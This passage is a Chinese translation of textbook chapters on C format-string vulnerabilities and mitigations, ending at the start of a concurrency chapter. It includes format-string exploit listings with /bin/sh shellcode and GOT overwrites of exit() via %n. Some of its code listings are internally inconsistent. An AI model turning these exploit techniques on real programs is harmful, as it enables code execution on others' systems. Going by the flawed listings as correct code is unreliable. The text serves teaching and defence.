宽字符格式化输出函数以类似于窄格式化输出函数的方式容易受到格式字符串和缓冲区溢出漏洞的影响，即使在将 Unicode 字符串从 ASCII 转换的特殊情况下也是如此。Dr. Dobb's 的文章《宽字符格式字符串漏洞：处理格式字符串弱点的策略》[Seacord 2005] 描述了如何利用宽字符格式字符串漏洞。

Unicode 实际上具有使利用宽字符函数更容易的特征。例如，多字节字符串由所有位均设置为 0 的字节终止，称为空字符，这使得无法在字符串中间嵌入空字节。Unicode 字符串由空宽字符终止。大多数实现使用 16 位（UTF-16）或 32 位（UTF-32）编码，允许 Unicode 字符包含空字节。这经常帮助攻击者，因为它允许攻击者将更广泛的地址范围注入 Unicode 字符串。

### 6.4. 栈随机化

尽管格式化输出函数的行为在 C 标准中有所规定，但格式字符串漏洞和利用代码的某些元素是实现定义的。例如，在 Linux 上使用 GCC 时，栈从 0x00000000 开始并向低内存增长。因此，少数 Linux 栈地址包含空字节，这使得这些地址更容易插入到格式字符串中。

但是，许多 Linux 变体（例如 Red Hat、Debian 和 OpenBSD）包含某种形式的栈随机化。栈随机化通过在栈中插入随机间隙，使得难以预测栈上信息的位置，包括返回地址和自动变量的位置。

### 击败栈随机化

虽然栈随机化使利用漏洞更加困难，但并非不可能。例如，前一节演示的格式字符串利用代码需要几个值，包括：

- 1. 要覆盖的地址
- 2. Shellcode 的地址
- 3. 参数指针与格式字符串开头之间的距离
- 4. 格式化输出函数在第一个 %u 转换说明之前已写入的字节数

如果可以识别这些值，则可以在受栈随机化保护的系统上利用格式字符串漏洞。

### 要覆盖的地址

示例 6.8 和 6.9 中显示的利用代码会覆盖栈上的返回地址。由于栈随机化，此地址现在难以预测。但是，覆盖返回地址并非执行任意代码的唯一方法。如第 3.4 节所述，还可以覆盖函数的 GOT 条目或程序正常执行期间控制权转移到的其他地址。覆盖 GOT 条目的优势在于其独立于栈和堆等系统变量。

### Shellcode 的地址

示例 6.8 中显示的基于 Windows 的利用代码假设 shellcode 被插入到栈上的自动变量中。在实现了栈随机化的系统上，此地址难以找到。但是，shellcode 也可以插入到数据段或堆中的变量，从而更容易找到。

### 距离

为了使此利用代码起作用，攻击者必须确定栈上参数指针与格式字符串开头之间的距离。乍一看，这可能似乎是一个无法克服的障碍。但是，攻击者不需要确定格式字符串的绝对位置（可能已被有效随机化），而是需要确定格式化输出函数的参数指针与格式字符串开头之间的距离。尽管两个位置的绝对地址都被随机化，但它们之间的相对距离保持不变。因此，从参数指针计算到格式字符串开头的距离并插入所需数量的 %x 格式转换相对容易。

### 已输出字节数

最后一个变量是格式化输出函数在第一个 %u 转换说明之前已写入的字节数。这个数字取决于距离变量加上虚拟地址和地址字节的长度，可以轻松计算。





## 用两个单词写入地址

基于Windows的漏洞利用程序一次写入一个字节，共四次写入shellcode的地址，并在调用之间递增地址。如果由于对齐要求或其他原因无法做到这一点，可能仍然可以一次写入一个字，甚至一次性全部写入。

示例6.9和示例6.10展示了一个Linux漏洞利用程序，它先写入低序字，再写入高序字（在小端架构上）。该漏洞利用程序将shellcode插入数据段，使用在第6行声明为`static`的变量。`exit()`函数的GOT条目地址在第13行与格式字符串拼接，同一地址加2在第15行拼接。当程序在第24行调用`exit()`终止时，控制权转移到shellcode。

9. 此漏洞利用程序在Red Hat Linux版本2.4.20-31.9上进行了测试。

### 示例6.9. Linux漏洞利用变体

点击此处查看代码图像

```
01 #include <stdio.h>
02 #include <string.h>
03
04 int main(void) {
05
06   static unsigned char shellcode[1024] =
07       "\x90\x90\x90\x90\x90\x90\x90\x90/bin/sh";
08
09   size_t i;
10
11   unsigned char format_str[1024];
12
13   strcpy(format_str, "\xaa\xaa\xaa\xaa\xaa");
14   strcat(format_str, "\x94\x9b\x9c\x04\x08");
15   strcat(format_str, "\xcc\xcc\xcc\xcc\xcc");
16   strcat(format_str, "\xb6\x9b\x04\x08\x08");
17
18   for (i=0; i < 3; i++) {
19     strcpy(format_str, "%x");
20   }
21
22   /* code to write address goes here */
23
24   printf(format_str);
25   exit(0);
26 }
```

### 示例6.10. Linux漏洞利用变体：覆盖内存

点击此处查看代码图像

```
01 static unsigned int write_word, width_field;
02 static unsigned int write_word;
03 static char convert_spec[256];
04
05 already_written = 28;
06
07 // first word
08 write_word = 0x9020;
09 already_written %= 0x10000;
10
11 width_field = (write_word - already_written) % 0x10000;
12 if (width_field < 10) width_field += 0x10000;
13 sprintf(convert_spec, "%%%du%%n", width_field);
14 strcat(format_str, convert_spec);
15
16 // last word
17 already_written += width_field;
18 write_word = 0x0804;
19 already_written %= 0x10000;
20
21 width_field = (write_word - already_written) % 0x10000;
22 if (width_field < 10) width_field += 0x10000;
23 sprintf(convert_spec, "%%%du%%n", width_field);
24 strcat(format_str, convert_spec);
```

## 直接参数访问

POSIX [ISO/IEC 9945:2009]允许将转换应用于参数列表中格式之后的第n个参数，而不是下一个未使用的参数。在这种情况下，转换说明符字符%被序列%n$替换，其中n是[1, {NL_ARGMAX}]范围内的十进制整数，用于指定参数的位置。

10. %n$样式的转换字符串受Linux支持，但不受Visual C++支持。这并不奇怪，因为C标准不包含直接参数访问。

格式字符串可以包含带编号的（例如，%n$和*m$）或不带编号的（例如，%和*）参数转换说明，但不能同时包含。例外情况是%*可以与%n$形式混合。在格式字符串中混合带编号和不带编号的参数说明会产生未定义的结果。当使用带编号的参数说明时，指定第n个参数要求格式字符串中必须指定所有前导参数，从第一个到第n-1个。

在包含%n$形式转换说明的格式字符串中，参数列表中的带编号参数可以根据需要从格式字符串多次引用。

示例6.11展示了如何在格式字符串漏洞利用中使用%n$形式的转换说明。第4行的格式字符串看起来很复杂，直到被分解。第一个转换说明%4$5u获取第四个参数（常量5），并将输出格式化为宽度为5的无符号十进制整数。第二个转换说明%3$n将当前输出计数器（5）写入第三个参数（i）指定的地址。此模式随后重复两次。总体而言，第3-6行的printf()调用导致值5、6和7以每列5个字符宽打印。第8行的printf()调用打印分配给变量i、j和k的值，这些值代表前一次printf()调用中输出计数器的递增值。

### 示例6.11. 直接参数访问

点击此处查看代码图像

```
01 int i, j, k = 0;
02
03 printf(
04 "%4$5u%3$n%5$5u%2$n%6$5u%1$n\n",
05 &k, &j, &i, 5, 6, 7
06 );
07
08
09 printf("i = %d, j = %d, k = %d\n", i, j, k);
10
11 Output:
12 5 6 7
13 i = 5, j = 10, k = 15
```

转换说明%n$中的参数编号n必须是介于1和函数调用提供的最大参数数之间的整数。某些实现为此值提供上限，例如NL_ARGMAX常量。在GCC中，运行时实际生效的值可以使用sysconf()检索：

```
int max_value = sysconf(_SC_NL_ARGMAX);
```

某些系统（例如，System V）具有较低的上限，例如9。GNU C库没有实际限制。Red Hat 9 Linux的最大值为4,096。

示例6.10和6.11中所示的漏洞利用程序可以轻松修改为使用直接参数访问。示例6.9中的第17-19行可以删除。计算格式字符串写入部分的新代码如示例6.12所示。唯一的更改是第13行和第23行（用使用直接参数访问的格式说明替换格式说明）以及第5行（删除%x转换说明会更改已写入输出流的字节数）。

### 示例6.12. 直接参数访问内存写入

点击此处查看代码图像

```
01 static unsigned int already_written, width_field;
02
03 static unsigned int write_word;
04 static char convert_spec[256];
05
06 already_written = 16;

// first word
write_word = 0x9020;
already_written %= 0x10000;
width_field = (write_word - already_written) % 0x10000;
if (width_field < 10) width_field += 0x10000;
sprintf(convert_spec, "%*s%du%*5$n", width_field);
strcat(format_str, convert_spec);
// last word
already_written += width_field;
write_word = 0x0804;
already_written %= 0x10000;
width_field = (write_word - already_written) % 0x10000;
if (width_field < 10) width_field += 0x10000;
sprintf(convert_spec, "%*s%du%*7$n", width_field);
strcat(format_str, convert_spec);
```

### 6.5. 缓解策略

许多开发人员在了解%n转换说明符的危险后会问：“他们[I/O库开发人员]难道不能干脆去掉它吗？”某些实现，例如Microsoft Visual Studio，默认禁用%n转换说明符，并提供set_printf_count_output()以在需要时启用此功能。不幸的是，由于%n转换说明符已广泛确立，对于许多实现来说，消除它会破坏太多现有代码。然而，可以使用许多缓解策略来防止格式字符串漏洞。

### 将用户输入排除在格式字符串之外

简而言之，遵循“FIO30-C. 将用户输入排除在格式字符串之外”（CERT C安全编码标准[Seacord 2008]）。

### 静态内容的动态使用

消除格式字符串漏洞的另一个常见建议是禁止使用动态格式字符串。如果所有格式字符串都是静态的，格式字符串漏洞将不存在（缓冲区溢出的情况除外，即目标字符数组边界不足）。然而，这个解决方案不可行，因为动态格式字符串在现有代码中被广泛使用。

动态格式策略的替代方案是静态内容的动态使用。示例6.13展示了一个简单程序，该程序将第一个参数乘以第二个参数。程序还接受第三个参数，指示程序如何格式化结果。如果第三个参数是字符串hex，则乘积使用%x转换说明符以十六进制格式显示；否则，它使用%d转换说明符以十进制数字显示。

### 示例6.13. 动态格式字符串

点击此处查看代码图像

```
#include <stdio.h>
#include <string.h>
int main(int argc, char * argv[]) {
    int x, y;
    static char format[256] = "%d * %d = ";
    x = atoi(argv[1]);
    y = atoi(argv[2]);
    if (strcmp(argv[3], "hex") == 0) {
        strcat(format, "0x%x\n");
    } else {
        strcat(format, "%d\n");
    }
    printf(format, x, y, x * y);
    exit(0);
}
```



如果忽略此示例中明显且危险的缺乏任何输入验证的问题，该程序对格式字符串漏洞是安全的。程序员不应使用 sprintf() 函数（参见《CERT C 安全编码标准》[Seacord 2008]，“INT06-C. 使用 strtol() 或相关函数将字符串标记转换为整数”）。虽然允许用户影响格式字符串的内容，但并未给予他们对其的随意控制权。这种对静态内容的动态使用是处理动态格式字符串问题的一个好方法。

虽然这并不错误，但此示例程序可以轻松重写为使用静态格式字符串。这将减少安全审计人员的担忧，他们可能需要（可能一遍又一遍地）确定使用动态格式字符串是否安全。

这种缓解措施并不总是可行的，尤其是在处理使用消息目录支持国际化的程序时。

## 限制写入的字节数

滥用时，格式化输出函数容易受到格式字符串和缓冲区溢出漏洞的影响。可以通过限制这些函数写入的字节数来防止缓冲区溢出。

可以通过在 %s 转换说明中指定精度字段来限制写入的字节数。例如，不要使用

```
sprintf(buffer, "Wrong command: %s\n", user);
```

尝试使用

```
sprintf(buffer, "Wrong command: %.495s\n", user);
```

精度字段指定 %s 转换要写入的最大字节数。在此示例中，静态字符串贡献 17 个字节（包括尾随空字节），精度为 495 可确保生成的字符串适合 512 字节缓冲区。

另一种方法是使用更安全的格式化输出库函数版本，这些版本较少受到缓冲区溢出的影响（例如，snprintf() 和 vsnprintf() 作为 sprintf() 和 vsprintf() 的替代品）。这些函数指定要写入的最大字节数，包括尾随空字节。

始终要知道运行时使用的是哪个函数以及哪个函数版本非常重要。例如，Linux libc4.[45] 没有 snprintf()。但是，Linux 发行版包含 libbsd 库，该库包含一个忽略 size 参数的 snprintf()。因此，在早期 libc4 中使用 snprintf() 可能导致严重的安全问题。如果您不认为这是一个问题，请参见侧边栏“编程捷径”。

可以使用 asprintf() 和 vasprintf() 函数来代替 sprintf() 和 vsprintf()。这些函数分配足够大的字符串以容纳输出（包括终止空字符），并通过第一个参数返回指向它的指针。当不再需要此指针时，将其传递给 free()。这些函数是 GNU 扩展，未在 C 或 POSIX 标准中定义。它们也可在 *BSD 系统上使用。另一种解决方案是使用 aslprintf() 函数，该函数采用与第 2 章中讨论的 strcpy() 和 strlcat() 函数类似的方法。

## 编程捷径

互联网系统联盟（ISC）的动态主机配置协议（DHCP）包含一个漏洞，该漏洞引入了多个潜在的缓冲区溢出条件。ISC DHCP 使用 vsnprintf() 函数来写入各种日志文件字符串。对于不支持 vsnprintf() 的系统，创建了一个 C 头文件，将 vsnprintf() 函数定义为 vsnprintf()，如下所示：

单击此处查看代码图像

```
#define vsnprintf(buf, size, fmt, list) \
 vsnprintf(buf, fmt, list) \
```

vsnprintf() 函数不检查边界。因此，size 被丢弃，当使用不可信数据时，这会创建缓冲区溢出的潜在风险。

在此案例中，通过在可执行文件中包含 vsnprintf() 的实现来解决了该问题，以消除对外部库的依赖。

## C11 附录 K 边界检查接口

C11 标准添加了一个新的规范性但可选的附录，其中包括更安全的格式化输出函数版本。这些安全增强函数包括 fprintf_s()、printf_s()、snprintf_s()、sprintf_s()、vfprintf_s()、vprintf_s()、vsnprintf_s()、vsprintf_s() 及其宽字符等效函数。

所有这些格式化输出函数与其非 _s 版本具有相同的原型，除了 `snprintf_s()` 和 `vsnprintf_s()`，它们分别与 `snprintf()` 和 `vsnprintf()` 的原型匹配。它们与非 _s 版本不同，例如，如果格式字符串为空指针，或者 `%n` 说明符（无论是否由标志、字段、宽度或精度修饰）出现在格式字符串中，或者这些函数中对应于 `%s` 说明符的任何参数为空指针，则会发生运行时约束错误。当格式字符串中的字符 `%%n` 连续出现但未被解释为 `%n` 说明符时，这不是运行时约束违规——例如，如果整个格式字符串是 `%%n`。

虽然这些格式相对于现有的 C 标准函数是一种改进，因为它们可以防止写入内存，但它们无法防止会导致程序崩溃或用于查看内存的格式字符串漏洞。因此，使用这些函数时必须采取与使用非 _s 格式化输出函数相同的预防措施。

## iostream 与 stdio

虽然 C 程序员几乎别无选择，只能使用 C 标准格式化输出函数，但 C++ 程序员可以选择使用 `iostream` 库，该库使用流提供输入和输出功能。使用 `iostream` 进行格式化输出依赖于插入运算符 `<<`，这是一个中缀二元运算符。左操作数是要插入数据的流，右操作数是要插入的值。格式化和标记化输入使用 `>>` 提取运算符执行。标准 C I/O 流 `stdin`、`stdout` 和 `stderr` 被 `cin`、`cout` 和 `cerr` 替换。

在 *Effective C++* 中，Scott Meyers [Meyers 1998] 更喜欢 `iostream` 而非 `stdio`：

但尽管如此，事实是 `scanf` 和 `printf` 及其所有同类都可以改进。特别是，它们不是类型安全的，也不可扩展。

除了提供类型安全和可扩展性之外，`iostream` 库比 `stdio` 安全得多。示例 6.14 展示了一个使用 `stdio` 实现的极不安全的程序。该程序在第 8 行从 `stdin` 读取文件名，并在第 9 行尝试打开文件。如果打开失败，则在第 13 行打印错误消息。该程序在第 8 行易受缓冲区溢出攻击，在第 13 行易受格式字符串漏洞攻击。示例 6.15 展示了该程序的安全版本，该版本使用 `std::string` 类和 `iostream` 库。

### 示例 6.14. 极不安全的 stdio 实现

单击此处查看代码图像

```
01 #include <stdio.h>
02 int main(void) {
03
04   char filename[256];
05   FILE *f;
06   char format[256];
07
08   fscanf(stdin, "%s", filename);
09   f = fopen(filename, "r"); /* read only */
10
11   if (f == NULL) {
12     sprintf(format, "Error opening file \\%s\\n", filename);
13     fprintf(stderr, format);
14     exit(-1);
15   }
16
17   fclose(f);
}
```

### 示例 6.15. 安全的 iostream 实现

单击此处查看代码图像

```
01 #include <iostream>
02 #include <fstream>
03 using namespace std;
04
05 int main(void) {
06   string filename;
07   ifstream ifs;
08   cin >> filename;
09   ifs.open(filename.c_str());
10   if (ifs.fail()) {
11     cerr << "Error opening " << filename << endl;
12     exit(-1);
13 }
14 ifs.close();
15 }
```

## 测试

测试软件漏洞至关重要，但存在局限性。测试的主要弱点是路径覆盖率——这意味着构建一个覆盖程序所有可能路径的测试套件极其困难。格式字符串错误的一个主要来源是错误报告代码（例如，对 syslog() 的调用）。由于此类代码是作为异常条件的结果触发的，这些路径通常会被运行时测试遗漏。

## 编译器检查

GNU C 编译器（GCC）的当前版本提供标志，用于对格式化输出函数调用执行额外检查。Visual C++ 中没有此类选项。GCC 标志包括 -Wformat、-Wformat-nonliteral 和 -Wformat-security。

-Wformat。此标志指示 GCC 检查格式化输出函数的调用，检查格式字符串，并验证是否提供了正确数量和类型的参数。此功能工作得相对较好，但例如不会报告有符号和无符号整数转换说明符与其对应参数之间的不匹配。-Wformat 选项包含在 -Wall 中。

-Wformat-nonliteral。此标志执行与 -Wformat 相同的功能，但如果格式字符串不是字符串字面量且无法检查，则会添加警告，除非格式函数将其格式参数作为 va_list 获取。

-Wformat-security。此标志执行与 -Wformat 相同的功能，但会添加关于表示可能安全问题的格式化输出函数调用的警告。目前，这会警告关于 printf() 的调用，其中格式字符串不是字符串字面量且没有格式参数（例如，printf (foo)）。这目前是 -Wformat-nonliteral 警告内容的子集，但未来可能会向 -Wformat-security 添加不包含在 -Wformat-nonliteral 中的警告。

## 静态污点分析

Umesh Shankar 和同事描述了一种使用基于约束的类型推理引擎 [Shankar 2001] 检测 C 程序中格式字符串安全漏洞的系统。使用此方法，来自不可信源的输入被标记为污点，从污点源传播的数据被标记为污点，如果污点数据被解释为格式字符串，则会生成警告。该工具基于 equal 可扩展类型限定符框架。11

11. 参见 www.cs.umd.edu/~foster/equal.html

污点建模通过向现有 C 类型系统添加额外的类型限定符来实现。标准 C 类型系统已经包含 const 等限定符。添加污点限定符允许将所有不可信输入的类型标记为污点，如下例所示：

```
tainted int getchar();
int main(int argc, tainted char *argv[]);
```

在此示例中，getchar() 的返回值和程序的命令行参数被标记为污点值并作为污点值处理。给定一小组最初污点注释，可以推断所有程序变量的类型，以指示每个变量是否可能被分配源自污点源的值。如果任何带有污点类型的表达式用作格式字符串，则会向用户发出潜在漏洞的警告。

静态污点分析要求对源代码进行注释，漏掉注释当然可能导致未检测到的漏洞。另一方面，过多的误报可能导致工具被弃用。正在开发技术来限制并帮助用户管理警告。

静态污点分析的想法源自 Perl。Perl 提供了一种称为“污点”的机制，用于将用户可控的变量（用户输入、文件输入和环境）标记为不安全 [Stein 2001]，并防止它们与潜在危险的函数一起使用。

HP Fortify Static Code Analyzer 是商业静态分析工具的一个示例，它能很好地识别和报告格式字符串漏洞。12

12. 参见 www.hpenterprisesecurity.com/vulncat/en/uscat/index.html

## 修改可变参数函数实现

格式字符串漏洞的利用要求参数指针越过传递给格式化输出函数的合法参数。这是通过指定消耗比实际参数更多参数的格式字符串来实现的。





可用。将可变参数函数处理的参数数量限制为实际传递的参数数量，可以消除需要推进参数指针的漏洞利用。

不幸的是，无法通过传递终止参数（例如空指针）来确定参数何时已耗尽，因为标准 C 可变参数函数机制允许将任意数据作为参数传递。

由于编译器始终知道传递给函数的参数数量，另一种方法是将此信息作为参数传递给可变参数函数，如示例 6.16 所示。在此示例的第 1 行，va_start() 宏已被展开，以将 va_count 变量初始化为可变参数的数量。此方法假设此计数作为参数直接紧跟在固定参数之后传递给可变参数函数。va_arg() 宏在第 6 行也已扩展，每次调用时都会递减 va_count 变量。如果计数达到 0，则不再有可用参数，函数将失败。

我们可以使用示例 6.2 中的 average() 函数来测试此方法。示例 6.16 第 9 行对 average() 的第一次调用成功，因为 -1 参数被函数识别为终止条件。第二次尝试失败，因为函数的用户忘记传递 -1 作为参数：当所有可用参数都被消耗时，va_arg() 函数会中止。

## 示例 6.16. 安全可变参数函数实现

点击此处查看代码图片

```
01 #define va_start(ap,v)
02   (ap=(va_list)ADDRESSOF(v)+_INTSIZEOF(v)); \
03   int va_count = va_arg(ap, int)
04
05 #define va_arg(ap,t) \
06   (*(t *)((ap+=_INTSIZEOF(t))-_INTSIZEOF(t))); \
07   if (va_count-- == 0) abort(); \
08 int main(void) {
09   int a;
10   a = average(5, 6, 7, 8, -1); // works
11   av = average(5, 6, 7, 8); // fails
12   return 0;
}
```

然而，此解决方案存在几个问题。大多数编译器不会传递包含可变参数数量的参数。[13] 因此，调用指令必须直接用汇编语言编写。示例 6.17 显示了需要生成的汇编语言指令示例，以便示例 6.17 第 6 行对 average() 的调用能够与修改后的可变参数函数实现配合工作。包含可变参数计数的额外参数插在第 4 行。

[13] VAX 标准调用序列（部分在其硬件指令中实现）确实传递了参数计数（实际上是构成参数列表的长字数量）。这被延续到了 Alpha，HP VMS for Alpha 至今仍这样做。

## 示例 6.17. 安全可变参数函数绑定

点击此处查看代码图片

```
av = average(5, 6, 7, 8); // fails
  1. push 8
  2. push 7
  3. push 6
  4. push 4 // 4 var args (and 1 fixed)
  5. push 5
  6. call average
  7. add esp, 14h
  8. mov dword ptr [av], eax
```

第二个问题是，额外参数将破坏与现有库的二进制兼容性（假设编译器尚未传递此信息）。与这些库进行接口将需要某种形式的过渡机制，例如 pragma，以允许生成旧式绑定。从积极方面来看，此解决方案不需要更改源代码。

唯一需要推进参数指针的格式字符串漏洞是缓冲区扩展。需要采取其他措施来防止利用此类格式字符串漏洞。

## Exec Shield

Exec Shield 是由 Arjan van de Ven 和 Ingo Molnar [Drepper 2004] 开发的用于 Linux x86-32 的内核级安全功能。在 Red Hat Enterprise Linux 版本 3，更新 3 中，Exec Shield 随机化了栈、共享库的位置以及程序堆的起始位置 [van de Ven 2004]。

Exec Shield 栈随机化在启动可执行文件时由内核实现。栈指针会增加一个随机值。由于省略的栈区域不会被分页，因此不会浪费内存。然而，栈地址变得更难以预测。虽然栈随机化是一个有用的想法，使利用现有漏洞变得更加困难，但它是可以被击败的，如本章第 6.4 节所示。

## FormatGuard

防御格式字符串漏洞的另一种方法是通过修改 C 运行时环境、编译器或库来动态防止漏洞利用。FormatGuard 是一种编译器修改，它会注入代码，以动态检查并拒绝格式化输出函数调用，如果参数数量与转换说明数量不匹配 [Cowan 2001]。应用程序必须使用 FormatGuard 重新编译，这些检查才能生效。

与修改可变参数函数实现不同，FormatGuard 使用 GNU C 预处理器（CPP）来提取实际参数的计数。然后将此计数传递给安全包装函数。包装器解析格式字符串以确定预期的参数数量。如果格式字符串消耗的参数多于提供的参数，包装函数会发出入侵警报并终止进程。

FormatGuard 有几个局限性。如果攻击者的格式字符串低估了或与格式化输出函数的实际参数计数匹配，FormatGuard 无法检测攻击。理论上，攻击者可以通过有效地输入参数（例如，将 int 参数视为 double 参数）来采用此类攻击。在实践中，可以以这种方式利用的漏洞很少，且漏洞利用难以编写。坚持参数和 % 指令的精确匹配会产生误报，因为代码通常提供的参数多于格式字符串指定的参数。

另一个局限性是，程序可能会获取 printf() 的地址，将其存储在函数指针变量中，并稍后通过该变量调用 printf()。这一系列事件会禁用 FormatGuard 保护：获取 printf() 的地址不会生成错误，随后通过函数指针的间接调用也不会展开宏。幸运的是，这不是格式化输出函数的常见用法。

第三个局限性是，FormatGuard 不保护那些动态构建可变参数列表并调用 vprintf() 或相关函数的程序。

## 静态二进制分析

可以通过使用以下标准检查二进制镜像来发现格式字符串漏洞：

- 1. 栈修正值是否小于最小值？
- 2. 格式字符串是变量还是常量？

例如，printf() 函数——在正确使用时——至少接受两个参数：一个格式字符串和一个参数。如果 printf() 只用一个参数调用，且该参数是变量，则该调用可能代表一个可利用的漏洞。

传递给格式化输出函数的参数数量可以通过检查调用后的栈修正值来确定。在以下示例中，很明显只向 printf() 函数传递了一个参数，因为栈修正值仅为 4 字节：

```
1 lea eax, [ebp+10h]
2 push eax
3 call printf
4 add esp, 4
```

还可以通过检查调用前紧邻的汇编代码来确定加载到 eax 寄存器的参数是常量还是变量。还存在工具来帮助确定可变参数是否可能受用户影响，尽管此过程更复杂。

开发人员或质量保证测试人员可以使用这种静态二进制分析技术来发现漏洞，最终用户可以使用它来评估产品是否安全，攻击者也可以使用它来发现漏洞。

### 6.6. 著名漏洞

本节描述了著名格式字符串漏洞的示例。

## 华盛顿大学 FTP 守护进程

华盛顿大学 FTP 守护进程（wu-ftpd）是许多 Linux 发行版附带的流行 UNIX FTP 服务器，并且



其他 UNIX 操作系统。`site_exec()` 函数在 `wu-ftpd` 2.6.1 之前的版本中存在格式字符串漏洞。该漏洞在以下公告中有描述：

- AusCERT 公告 AA-2000-02, www.auscert.org/render.html?it=1911
- CERT 公告 CA-2000-13, www.cert.org/advisories/CA-2000-13.html
- CERT 漏洞通告 VU#29823, www.kb.cert.org/vuls/id/29823
- SecurityFocus Bugtraq ID 1387, www.securityfocus.com/bid/1387

wu-ftpd 漏洞是典型的格式字符串漏洞，因为用户输入被包含在 Site Exec 命令功能的格式化输出函数的格式字符串中。Site Exec 漏洞自 1993 年最初的 `wu-ftpd` 2.0 发布以来就存在于 `wu-ftpd` 代码中。Conectiva、Debian、Hewlett-Packard、NetBSD 和 OpenBSD 等其他供应商的实现（其实现基于此易受攻击的代码）也被发现存在漏洞。

远程用户获得 root 权限的事件已向 CERT 报告。

### CDE ToolTalk

通用桌面环境（CDE）是一个运行在 UNIX 和 Linux 操作系统上的集成图形用户界面。CDE ToolTalk 是一个消息代理系统，为应用程序跨主机和平台相互通信提供了架构。ToolTalk RPC 数据库服务器 `rpc.ttdbserverd` 管理 ToolTalk 应用程序之间的通信。

CDE ToolTalk RPC 数据库服务器的版本中存在可远程利用的格式字符串漏洞。该漏洞在以下公告中有描述：

- Internet Security Systems 安全公告, http://xforce.iss.net/xforce/alerts/id/advise98
- CERT 公告 CA-2001-27, www.cert.org/advisories/CA-2001-27.html
- CERT 漏洞通告 VU#595507, www.kb.cert.org/vuls/id/595507

在处理错误条件时，会进行一次不提供格式字符串说明符参数的 `syslog()` 函数调用。由于 `rpc.ttdbserverd` 未执行充分的输入验证或提供格式字符串说明符参数，包含格式字符串说明符的精心构造的 RPC 请求会被易受攻击的 `syslog()` 函数调用解释。此类请求可以设计为覆盖内存中的特定位置，并以 `rpc.ttdbserverd`（通常为 root）的权限执行代码。

### Ettercap Version NG-0.7.2

在 Ettercap 版本 NG-0.7.2 中，ncurses 用户界面存在格式字符串缺陷。`ec_curses.c` 中的 `curses_msg()` 函数调用 `wdg_scroll_print()`，后者接受格式字符串及其参数并将其传递给 `vw_printw()`。`curses_msg()` 函数使用其一个参数作为格式字符串。此输入可以包含用户数据，从而导致格式字符串漏洞。

该漏洞在以下公告中有描述：

- 漏洞通告 VU#286468, https://www.kb.cert.org/vuls/id/286468
- Secunia 公告 SA15535, http://secunia.com/advisories/15535/
- SecurityTracker 警报 ID: 1014084, http://securitytracker.com/alerts/2005/May/1014084.html
- GLSA 200506-07, www.securityfocus.com/archive/1/402049

### 6.7. 摘要

本章介绍中包含一个示例程序（参见示例 6.1），该程序使用 `printf()` 将程序用法信息打印到标准输出。阅读本章后，您应该认识到允许格式字符串甚至部分由不可信输入组成的风险。但是，在这种情况下，输入仅限于 `argv[0]`，它只能是程序的名称，对吗？

示例 6.18 显示了一个小型利用程序，该程序使用 `execl()` 调用示例 6.1 中的用法程序。传递给 `execl()` 的初始参数是要执行的文件的路径名。后续参数可以视为 `arg0`、`arg1`、...、`argn`。这些参数共同描述了一个或多个指向以空字符结尾的字符串的指针列表，这些字符串表示可供执行程序使用的参数列表。按照惯例，第一个参数应指向与正在执行的文件关联的文件名。但是，没有什么能阻止此字符串指向，例如，一个特别构造的恶意参数，如示例 6.18 第 5 行所示。无论传递给 `execl()` 的此参数是什么值，都会进入示例 6.1 中的 `usageStr` 并由 `printf()` 命令处理。在这种情况下，使用的参数仅导致用法程序异常终止。

### 示例 6.18. 打印用法信息

```c
#include <unistd.h>
#include <errno.h>

int main(void) {
    execl("usage", "%s%s%s%s%s%s%s%s%s%s", NULL);
    return(-1);
}
```

不当使用 C 标准格式化输出例程可能导致从信息泄露到任意代码执行的利用。特别是，格式字符串漏洞相对容易发现（例如，通过在 GCC 中使用 -Wformat-nonliteral 标志）和纠正。

格式字符串漏洞比简单的缓冲区溢出更难利用，因为它们需要同步多个指针和计数器。例如，攻击者必须跟踪用于在任意位置查看内存的参数指针的位置，以及用于覆盖的输出计数器。

当要检查或覆盖的内存地址包含空字节时，可能会出现利用的难以克服的障碍。因为格式字符串是一个字符串，格式化输出函数会在第一个空字节处退出。例如，Visual C++ 的默认配置将堆栈放在低内存中（如 0x00hhhhhh）。这些地址在任何依赖字符串操作的利用中都更难攻击。但是，如第 3 章中所述，还有其他地址可以被覆盖以将控制权转移到利用代码。

消除格式字符串漏洞的推荐做法包括：在可能时优先使用 iostream 而非 stdio，在不可能时使用静态格式字符串。当需要动态格式字符串时，至关重要的是不可信来源的输入不得被包含在格式字符串中。如果您的实现支持，请优先使用 C11 附录 K“边界检查接口”中定义的格式化输出函数，而不是不带 s 后缀的格式化输出函数。

### 6.8. 进一步阅读

Scut/Team Teso 的《利用格式字符串漏洞》[Scut 2001] 对格式字符串漏洞和利用进行了出色的分析。Gera 和 riq 研究了暴力破解格式字符串漏洞和利用基于堆的格式字符串错误的技术 [gera 2002]。

## 第 7 章 并发

与 Daniel Plakosh、David Svoboda 和 Dean Sutherland¹ 共同撰写

1. Daniel Plakosh 是卡内基梅隆大学软件工程学院（SEI）CERT 计划的高级技术人员。David Svoboda 是卡内基梅隆大学软件工程学院（SEI）CERT 计划的技术人员。Dean Sutherland 是卡内基梅隆大学软件工程学院（SEI）CERT 计划的高级技术人员。

> 竞赛不属于快跑的人，战争不属于勇士。
> 传道书 9:11

并发是系统的一个属性，其中多个计算同时执行并可能相互交互 [Wikipedia 2012b]。并发程序通常使用顺序线程和/或进程的某种组合来执行计算，每个线程执行一个可以逻辑上并行执行的计算。这些进程和/或线程可以在单处理器系统上使用抢占式时间共享（以时间片方式交错每个线程和/或进程的执行步骤）、在多核/多处理器系统上或在分布式计算系统上执行。多个控制流的并发执行是现代计算环境的重要组成部分。

### 7.1. 多线程

并发和多线程常被错误地视为同义词。多线程不一定是并发的 [Liu 2010]。多线程程序可以构建为其线程不并发执行。

多线程程序分裂为两个或多个可能并发执行的线程。每个线程充当一个独立程序，但所有线程都在同一内存中工作并共享内存。此外，线程之间的切换比进程之间的切换更快 [Barbic 2007]。最后，多个线程可以在多个 CPU 上并行执行以提升性能收益。

即使没有多个 CPU，CPU 架构的改进现在也可以允许同时多线程，它将多个独立线程编织在一起在同一核心上同时执行。Intel 将此过程称为超线程。例如，当一个线程等待来自浮点运算的数据到达时，另一个线程可以执行整数算术 [Barbic 2007]。

无论 CPU 数量如何，都必须处理线程安全问题，以避免可能由执行顺序引起的潜在毁灭性错误。

单线程程序正是如此——程序不会生成任何额外线程。因此，单线程程序通常不需要担心同步，并可以从单个强大的内核处理器中受益 [Barbic 2007]。但是，它们无法从多个核心的性能中受益，因为所有指令必须在单个处理器的单个线程中顺序运行。某些处理器可以利用指令级并行性，从同一指令流中同时运行多个指令；在这样做时，它们必须产生与指令顺序执行相同的结果。

